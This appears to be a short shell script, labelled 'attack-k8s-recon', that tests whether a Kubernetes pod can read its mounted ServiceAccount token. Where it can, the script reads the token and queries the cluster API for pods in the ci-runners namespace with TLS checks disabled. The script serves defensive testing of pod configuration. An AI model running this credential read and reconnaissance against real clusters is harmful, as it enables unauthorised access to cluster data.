#!/bin/sh
set -u

echo "[attack-k8s-recon] Checking for mounted Kubernetes ServiceAccount token..."
SA_TOKEN_FILE="/var/run/secrets/kubernetes.io/serviceaccount/token"

if [ ! -r "$SA_TOKEN_FILE" ]; then
  echo "[attack-k8s-recon] Token NOT present at $SA_TOKEN_FILE (automountServiceAccountToken=false)."
  echo "[attack-k8s-recon] Kubernetes API recon prevented at pod spec layer!"
  exit 0
fi

SA_TOKEN="$(cat "$SA_TOKEN_FILE")"
echo "[attack-k8s-recon] Read ServiceAccount token (len=${#SA_TOKEN}). Querying Kubernetes API directly..."

HTTP_CODE="$(curl -sk --noproxy '*' -o /workspace/k8s_pods.json -w "%{http_code}" \
  -H "Authorization: Bearer $SA_TOKEN" \
  "https://kubernetes.default.svc/api/v1/namespaces/ci-runners/pods" || true)"

echo "[attack-k8s-recon] Kubernetes API response: HTTP $HTTP_CODE"
head -c 400 /workspace/k8s_pods.json 2>/dev/null || true
echo ""
